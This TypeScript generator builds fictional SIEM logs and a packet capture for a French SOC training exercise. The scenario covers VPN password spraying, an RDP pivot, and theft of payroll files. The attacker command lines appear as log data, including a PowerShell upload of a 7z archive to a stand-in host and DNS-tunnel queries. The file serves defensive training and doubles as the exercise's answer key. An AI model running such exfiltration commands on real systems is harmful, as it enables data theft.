import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import {
  dnsQuery,
  dnsResponse,
  PcapWriter,
  text,
  tlsClientHello,
  type Endpoint,
} from './pcap-writer.ts';

/**
 * ⚠ SPOILERS — Générateur déterministe des données de la room « soc-nuit-agitee ».
 * Toutes les données sont fictives (plages d'adresses de documentation RFC 5737, domaines .lab).
 *
 * Scénario : pulvérisation de mots de passe (password spraying) sur la passerelle VPN, connexion réussie
 * d'un compte, rebond RDP sur un serveur de fichiers, archivage, exfiltration par tunnel DNS et HTTP.
 * Bruit : connexions légitimes, fautes de frappe, script de sauvegarde mal configuré (leurre).
 */

export const SOC = {
  slug: 'soc-nuit-agitee',
  sprayIp: '198.51.100.23',
  decoyIp: '203.0.113.250',
  compromised: 'j.moreau',
  vpnIp: '10.8.0.57',
  server: 'SRV-FICHIERS-02',
  serverIp: '10.20.4.15',
  tunnelDomain: 'cdn-sync-update.lab',
  exfilHost: 'files.cdn-sync-update.lab',
  exfilIp: '198.51.100.77',
  exfilFile: 'paie_2026_T4.7z',
} as const;

/** Générateur pseudo-aléatoire mulberry32 (reproductible). */
export function prng(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const USERS = [
  'a.bernard',
  'a.dupont',
  'b.leroy',
  'c.faure',
  'c.roux',
  'd.blanc',
  'e.garnier',
  'e.chevalier',
  'f.morel',
  'g.fournier',
  'h.girard',
  'i.andre',
  'j.moreau',
  'j.mercier',
  'k.durand',
  'l.lambert',
  'l.bonnet',
  'm.francois',
  'm.martinez',
  'n.legrand',
  'o.gauthier',
  'p.garcia',
  'p.perrin',
  'q.robin',
  'r.clement',
  's.morin',
  's.nicolas',
  't.henry',
  't.roussel',
  'v.mathieu',
  'v.gautier',
  'w.masson',
  'x.marchand',
  'y.duval',
  'z.denis',
  'a.dumont',
  'b.marie',
  'c.lemaire',
  'd.noel',
  'e.meyer',
  'f.dufour',
  'g.meunier',
  'h.brun',
  'i.blanchard',
  'j.giraud',
];

const T0 = Date.parse('2026-12-14T21:00:00Z');
const MIN = 60_000;

function iso(ms: number): string {
  return new Date(Math.round(ms)).toISOString();
}

export function generateSiem(): { vpn: string; windows: string } {
  const rnd = prng(20261214);
  const pick = <T>(arr: readonly T[]): T => arr[Math.floor(rnd() * arr.length)]!;
  const vpn: Record<string, unknown>[] = [];
  const win: Record<string, unknown>[] = [];
  const homeIp = new Map(
    USERS.map((u, i) => [u, `${i % 2 ? '192.0.2' : '203.0.113'}.${10 + i * 3}`]),
  );
  const vpnLease = new Map(USERS.map((u, i) => [u, `10.8.0.${100 + i}`]));
  vpnLease.set(SOC.compromised, SOC.vpnIp);

  const vpnEvent = (
    ts: number,
    user: string,
    ip: string,
    outcome: 'success' | 'failure',
    extra: Record<string, unknown> = {},
  ) =>
    vpn.push({
      '@timestamp': iso(ts),
      event: { dataset: 'vpn.auth', action: 'vpn-login', outcome },
      user: { name: user },
      source: { ip, geo: { country: ip.startsWith('198.51.100.') ? 'NL' : 'FR' } },
      observer: { name: 'vpn-gw-01' },
      ...(outcome === 'success'
        ? { vpn: { assigned_ip: vpnLease.get(user) ?? '10.8.0.250' } }
        : { failure: { reason: 'invalid_credentials' } }),
      ...extra,
    });

  // Activité légitime (astreintes, télétravail tardif) + fautes de frappe.
  for (let i = 0; i < 110; i++) {
    const user = pick(USERS.filter((u) => u !== SOC.compromised));
    const ts = T0 + rnd() * 8 * 60 * MIN;
    if (rnd() < 0.15) vpnEvent(ts - 20_000, user, homeIp.get(user)!, 'failure');
    vpnEvent(ts, user, homeIp.get(user)!, 'success');
  }
  // Leurre : script de sauvegarde au mot de passe périmé (un seul compte, toutes les 3 minutes).
  for (let ts = T0 + 2 * MIN; ts < T0 + 8 * 60 * MIN; ts += 3 * MIN) {
    vpnEvent(ts + rnd() * 5000, 'svc-backup', SOC.decoyIp, 'failure', {
      user_agent: { original: 'backup-agent/2.1' },
    });
  }
  // Pulvérisation : 3 mots de passe courants essayés sur tous les comptes (23:10 → 23:40).
  const sprayStart = Date.parse('2026-12-14T23:10:00Z');
  let k = 0;
  for (let round = 0; round < 3; round++) {
    for (const user of USERS) {
      const ts = sprayStart + k * 13_000 + rnd() * 4000;
      k++;
      if (round === 2 && user === SOC.compromised) continue;
      vpnEvent(ts, user, SOC.sprayIp, 'failure', {
        user_agent: { original: 'python-requests/2.32' },
      });
    }
  }
  const successAt = Date.parse('2026-12-14T23:41:07Z');
  vpnEvent(successAt, SOC.compromised, SOC.sprayIp, 'success', {
    user_agent: { original: 'python-requests/2.32' },
  });

  // Windows : ouvertures de session réseau (type 3) habituelles et fermetures.
  const hosts = ['SRV-AD-01', 'SRV-MAIL-01', 'SRV-FICHIERS-01', SOC.server, 'SRV-COMPTA-03'];
  const procs = [
    ['C:\\Windows\\System32\\svchost.exe', 'C:\\Windows\\System32\\services.exe'],
    ['C:\\Windows\\System32\\taskhostw.exe', 'C:\\Windows\\System32\\svchost.exe'],
    ['C:\\Program Files\\Veeam\\Backup\\VeeamAgent.exe', 'C:\\Windows\\System32\\services.exe'],
    ['C:\\Windows\\System32\\wbem\\WmiPrvSE.exe', 'C:\\Windows\\System32\\svchost.exe'],
  ] as const;
  for (let i = 0; i < 260; i++) {
    const ts = T0 + rnd() * 8 * 60 * MIN;
    const host = pick(hosts);
    if (rnd() < 0.55) {
      const user = pick(USERS.filter((u) => u !== SOC.compromised));
      win.push({
        '@timestamp': iso(ts),
        event: {
          code: 4624,
          action: 'logon',
          outcome: 'success',
          provider: 'Microsoft-Windows-Security-Auditing',
        },
        host: { name: host },
        user: { name: user },
        winlog: { logon: { type: 3 } },
        source: { ip: `10.20.${1 + Math.floor(rnd() * 3)}.${20 + Math.floor(rnd() * 200)}` },
      });
    } else {
      const [exe, parent] = pick(procs);
      win.push({
        '@timestamp': iso(ts),
        event: {
          code: 4688,
          action: 'process-created',
          provider: 'Microsoft-Windows-Security-Auditing',
        },
        host: { name: host },
        user: { name: 'SYSTEM' },
        process: { executable: exe, command_line: `"${exe}"`, parent: { executable: parent } },
      });
    }
  }
  // Session RDP de l'attaquant puis préparation de l'exfiltration.
  const rdp = Date.parse('2026-12-14T23:52:31Z');
  win.push({
    '@timestamp': iso(rdp),
    event: {
      code: 4624,
      action: 'logon',
      outcome: 'success',
      provider: 'Microsoft-Windows-Security-Auditing',
    },
    host: { name: SOC.server },
    user: { name: SOC.compromised },
    winlog: { logon: { type: 10 } },
    source: { ip: SOC.vpnIp },
  });
  const attacker = [
    ['C:\\Windows\\System32\\cmd.exe', 'C:\\Windows\\explorer.exe', 'cmd.exe /c whoami /groups'],
    ['C:\\Windows\\System32\\net.exe', 'C:\\Windows\\System32\\cmd.exe', 'net share'],
    [
      'C:\\Program Files\\7-Zip\\7z.exe',
      'C:\\Windows\\System32\\cmd.exe',
      `7z.exe a -pHiver2026 C:\\Users\\Public\\${SOC.exfilFile} D:\\Partages\\RH\\Paie\\2026-T4\\*`,
    ],
    [
      'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      'C:\\Windows\\System32\\cmd.exe',
      `powershell.exe -nop -c "Invoke-WebRequest -Uri http://${SOC.exfilHost}/upload -Method Post -InFile C:\\Users\\Public\\${SOC.exfilFile}"`,
    ],
  ] as const;
  attacker.forEach(([exe, parent, cmd], i) => {
    win.push({
      '@timestamp': iso(rdp + (i + 1) * 47_000),
      event: {
        code: 4688,
        action: 'process-created',
        provider: 'Microsoft-Windows-Security-Auditing',
      },
      host: { name: SOC.server },
      user: { name: SOC.compromised },
      process: { executable: exe, command_line: cmd, parent: { executable: parent } },
    });
  });

  const byTime = (a: Record<string, unknown>, b: Record<string, unknown>) =>
    String(a['@timestamp']).localeCompare(String(b['@timestamp']));
  return {
    vpn: `${vpn
      .sort(byTime)
      .map((e) => JSON.stringify(e))
      .join('\n')}\n`,
    windows: `${win
      .sort(byTime)
      .map((e) => JSON.stringify(e))
      .join('\n')}\n`,
  };
}

export function generatePcap(): Uint8Array {
  const rnd = prng(15122026);
  const w = new PcapWriter();
  const srv: Endpoint = { mac: '00:15:5d:04:0f:02', ip: SOC.serverIp };
  const dns: Endpoint = { mac: '00:15:5d:00:00:53', ip: '10.20.0.53' };
  const gw: Endpoint = { mac: '00:15:5d:00:00:01', ip: '10.20.0.1' };
  const viaGw = (ip: string): Endpoint => ({ mac: gw.mac, ip });
  const start = Date.parse('2026-12-14T23:55:00Z');
  let id = 0x2a10;
  let port = 50_000;

  const resolve = (ts: number, name: string, answer: string | null, type: 'A' | 'TXT' = 'A') => {
    const qid = id++;
    const sport = port++;
    w.udp(ts, srv, sport, dns, 53, dnsQuery(qid, name, type));
    w.udp(
      ts + 1.5 + rnd() * 3,
      dns,
      53,
      srv,
      sport,
      answer === null
        ? dnsResponse(qid, name, type, [], 3)
        : dnsResponse(qid, name, type, [answer]),
    );
  };

  // Trafic légitime : résolutions internes, synchronisation horaire, HTTPS vers la messagerie collaborative.
  const benign = [
    ['intranet.heliodore.lab', '10.20.1.10'],
    ['srv-ad-01.heliodore.lab', '10.20.0.10'],
    ['wsus.heliodore.lab', '10.20.1.30'],
    ['collab.exemple-saas.lab', '203.0.113.40'],
    ['ocsp.exemple-pki.lab', '203.0.113.41'],
  ] as const;
  for (let i = 0; i < 40; i++) {
    const [name, ip] = benign[Math.floor(rnd() * benign.length)]!;
    resolve(start + rnd() * 9 * MIN, name, ip);
  }
  for (let i = 0; i < 6; i++) {
    const ts = start + 30_000 + i * 80_000 + rnd() * 10_000;
    w.tcpSession(
      ts,
      srv,
      port++,
      viaGw('203.0.113.40'),
      443,
      [
        { from: 'client', data: tlsClientHello('collab.exemple-saas.lab') },
        { from: 'server', data: Uint8Array.from([0x16, 0x03, 0x03, 0x00, 0x04, 0x02, 0, 0, 0]) },
      ],
      0x20000000 + i * 977,
    );
  }

  // Tunnel DNS : le contenu de l'archive part en morceaux hexadécimaux dans des sous-domaines (requêtes TXT).
  const secretChunk = (n: number) => {
    let s = '';
    for (let i = 0; i < 30; i++) s += Math.floor(rnd() * 16).toString(16);
    return `${n.toString(16).padStart(4, '0')}${s}`;
  };
  const tunnelStart = start + 3 * MIN;
  for (let n = 0; n < 120; n++) {
    const name = `${secretChunk(n)}.t.${SOC.tunnelDomain}`;
    resolve(tunnelStart + n * 1500 + rnd() * 400, name, `ok-${n}`, 'TXT');
  }

  // Exfiltration HTTP en clair (multipart) de l'archive vers un serveur externe.
  const exfilAt = start + 7 * MIN;
  resolve(exfilAt - 900, SOC.exfilHost, SOC.exfilIp);
  const boundary = '----WebKitFormBoundaryHel10d0r3';
  const fakeArchive = Array.from({ length: 2600 }, (_, i) =>
    String.fromCharCode(33 + ((i * 37 + 11) % 90)),
  ).join('');
  const body =
    `--${boundary}\r\nContent-Disposition: form-data; name="file"; filename="${SOC.exfilFile}"\r\n` +
    `Content-Type: application/x-7z-compressed\r\n\r\n7z\u00bc\u00af'\u001c${fakeArchive}\r\n--${boundary}--\r\n`;
  const request =
    `POST /upload HTTP/1.1\r\nHost: ${SOC.exfilHost}\r\nUser-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; fr-FR) WindowsPowerShell/5.1\r\n` +
    `Content-Type: multipart/form-data; boundary=${boundary}\r\nContent-Length: ${Buffer.byteLength(body, 'latin1')}\r\nConnection: close\r\n\r\n${body}`;
  const response =
    'HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: application/json\r\nContent-Length: 27\r\nConnection: close\r\n\r\n{"status":"stored","id":42}';
  w.tcpSession(
    exfilAt,
    srv,
    51_337,
    viaGw(SOC.exfilIp),
    80,
    [
      { from: 'client', data: Uint8Array.from(Buffer.from(request, 'latin1')) },
      { from: 'server', data: text(response) },
    ],
    0x5eed1234,
  );

  return w.toBuffer();
}

/** Écrit les jeux de données dans content/rooms/soc-nuit-agitee/. */
export function writeSocRoomData(contentDir: string): string[] {
  const dir = join(contentDir, 'rooms', SOC.slug);
  mkdirSync(join(dir, 'siem'), { recursive: true });
  mkdirSync(join(dir, 'pcap'), { recursive: true });
  const { vpn, windows } = generateSiem();
  const files: [string, string | Uint8Array][] = [
    ['siem/vpn-auth.jsonl', vpn],
    ['siem/windows-security.jsonl', windows],
    ['pcap/srv-fichiers-02.pcap', generatePcap()],
  ];
  for (const [rel, content] of files) writeFileSync(join(dir, ...rel.split('/')), content);
  return files.map(([rel]) => `${SOC.slug}/${rel}`);
}
